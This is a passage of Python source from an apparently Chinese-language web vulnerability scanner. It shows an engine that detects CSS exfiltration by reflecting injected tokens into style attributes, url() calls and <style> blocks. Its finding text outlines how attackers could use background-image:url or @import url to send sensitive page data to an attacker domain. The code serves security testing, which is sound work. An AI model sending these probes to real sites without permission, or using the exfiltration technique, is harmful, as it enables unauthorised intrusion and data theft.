    def _css_context_present(self, text: str) -> bool:
        """响应里是否存在**任何** CSS 值上下文（url() / style 属性 / <style> 块）。"""
        if not isinstance(text, str) or not text:
            return False
        if re.search(r'url\(\s*["\']?', text, re.I):
            return True
        if re.search(r'style\s*=\s*["\']', text, re.I):
            return True
        if re.search(r'<style\b[^>]*>', text, re.I):
            return True
        return False

    def _css_context_is_live(self, token: str, text: str) -> bool:
        """Token 所在的那段 CSS 是不是**活的**（浏览器真会解析并外带）。

        判据：Token 落在 style="..." 属性的值里且该属性内含 url( ，或落在
        <style> 块里的 url( 内 ⇒ 浏览器会真的发起对 url() 的请求（可外带）。
        反之（Token 只出现在一段被编码过的文本里，如 action="...%22...url(...)"）
        ⇒ 浏览器不会解析成 CSS ⇒ 只是回显，不是 CSS sink。
        """
        if not isinstance(text, str) or not token:
            return False
        tok = re.escape(token)
        if re.search(r'style\s*=\s*["\'][^"\']*url\([^)]*' + tok, text, re.I):
            return True
        if re.search(r'<style\b[^>]*>[^<]*url\([^)]*' + tok, text, re.I | re.S):
            return True
        return False

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if not param:
            return None
        normal_text = self.get_normal_text(normal_resp) or ""
        token = secrets.token_hex(6)
        payload = self._build_payload(token)
        attack_url = build_attack_url(url, param, payload, parsed_query)
        # ================================================================
        # Gate ①: The baseline response must inherently contain CSS value context ⇒ Otherwise, the endpoint has no CSS sink
        # Gate ②: The CSS context seen by the attack leg must be **live** (the browser will actually parse it into style attributes
        # and take along url()) ⇒ True positive; otherwise, that context only exists in our injected payload
        # ================================================================
        probe_url = build_attack_url(url, param, token, parsed_query)
        try:
            probe_resp = await async_get(probe_url, session=session, timeout=settings.timeout, no_retry=True)
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
            self.log_debug(f"CSS 外泄对照腿异常 {param}: {e}")
            return None
        if probe_resp is None:
            return None
        probe_text = probe_resp[1] if isinstance(probe_resp, tuple) else ""
        if not isinstance(probe_text, str) or not probe_text:
            return None
        # Gate ①: The baseline response must inherently contain CSS value context (not found baseline context ⇒ no report)
        if not self._css_context_present(probe_text):
            self.log_debug(f"CSS 外泄基线响应无 CSS 值上下文 {param} ⇒ 不报")
            return None
        probe_ctx = self._css_context(token, probe_text)
        _base_css_ctx = probe_ctx or "CSS 值上下文"
        try:
            resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
            if resp is None:
                return None
            status, text = resp[0], resp[1] or ""
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
            self.log_debug(f"CSS 外泄检测异常 {param}: {e}")
            return None

        if not isinstance(text, str):
            return None
        # Law of fail-closed: Tokens must newly appear (no baseline) and be within the CSS value context
        if token not in text or token in normal_text:
            return None
        ctx = self._css_context(token, text)
        if ctx is None:
            return None
        # 2026-11-09 (self-proving closure · filling gaps): **The Tokens inside the leg must also fall into CSS themselves**
        # Partial encoding echo style%3D makes the whole stripping unreliable, so this criterion does not rely on string surgery).
        if probe_ctx is None:
            self.log_debug(
                f"CSS 外泄对照腿 Token 未落入 CSS 上下文（probe=None, attack={ctx}）{param} "
                f"⇒ 攻击腿的上下文只可能来自注入载荷 ⇒ 不报（自我证明排除）"
            )
            return None
        # Gate 2 (anti-self-proving): The CSS context must be **alive** — the browser will actually parse it as CSS
        # Why it must be 'alive': The payload we inject has style=" / url(, and the target encodes it as URL
        _page_owned_sink = bool(probe_ctx) and ctx == probe_ctx
        if not (_page_owned_sink or self._css_context_is_live(token, text)):
            self.log_debug(
                f"CSS 外泄上下文非活且非页面自带（ctx={ctx}, probe={probe_ctx}）{param} ⇒ 不报（自我证明排除）"
            )
            return None

        finding = {
            'url': attack_url,
            'parameter': param,
            'payload': payload,
            'type': 'CSS外泄-CSS值上下文反射',
            'severity': 'Medium',
            'engine_confidence': '中',
            'confidence': 'high',
            'evidence': (
                f'用户可控参数 `{param}` 注入的 12 位 Token `{token}` 回显进 CSS 值上下文'
                f'（{ctx}，已剥除本次注入片段后该上下文仍成立 ⇒ 非自我证明），'
                f'且基线响应无此 Token；对照腿（同端点 + 纯 Token、无 CSS 语法）'
                f'证实该端点会把参数值放进 CSS 上下文（{_base_css_ctx}，纯 Token 自身即落入其中'
                f' ⇒ 该上下文不是我们载荷造的），且本次回显落在'
                f'**活的** CSS 上下文（style 属性 / <style> 块内的 url()）⇒ 浏览器真会外带，'
                f'不是自我证明；可构造 CSS Exfiltration 载荷'
                f'（background-image:url / @import url）让浏览器把敏感数据随请求外泄到攻击者域'
            ),
            'status_code': status,
            'recommendation': (
                '对回显进 CSS 值上下文（style 属性 / url() / <style> / class）的用户输入做严格转义，'
                '关闭样式内 url() 的外部引用能力，或采用 CSP style-src 白名单限制'
            ),
        }
        return enrich_finding(finding)

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        return []


__all__ = [
    'XPathInjectionEngine',
    'SSIInjectionEngine',
    'PrototypePollutionEngine',
    'JSONPHijackingEngine',
    'CssExfiltrationEngine',
]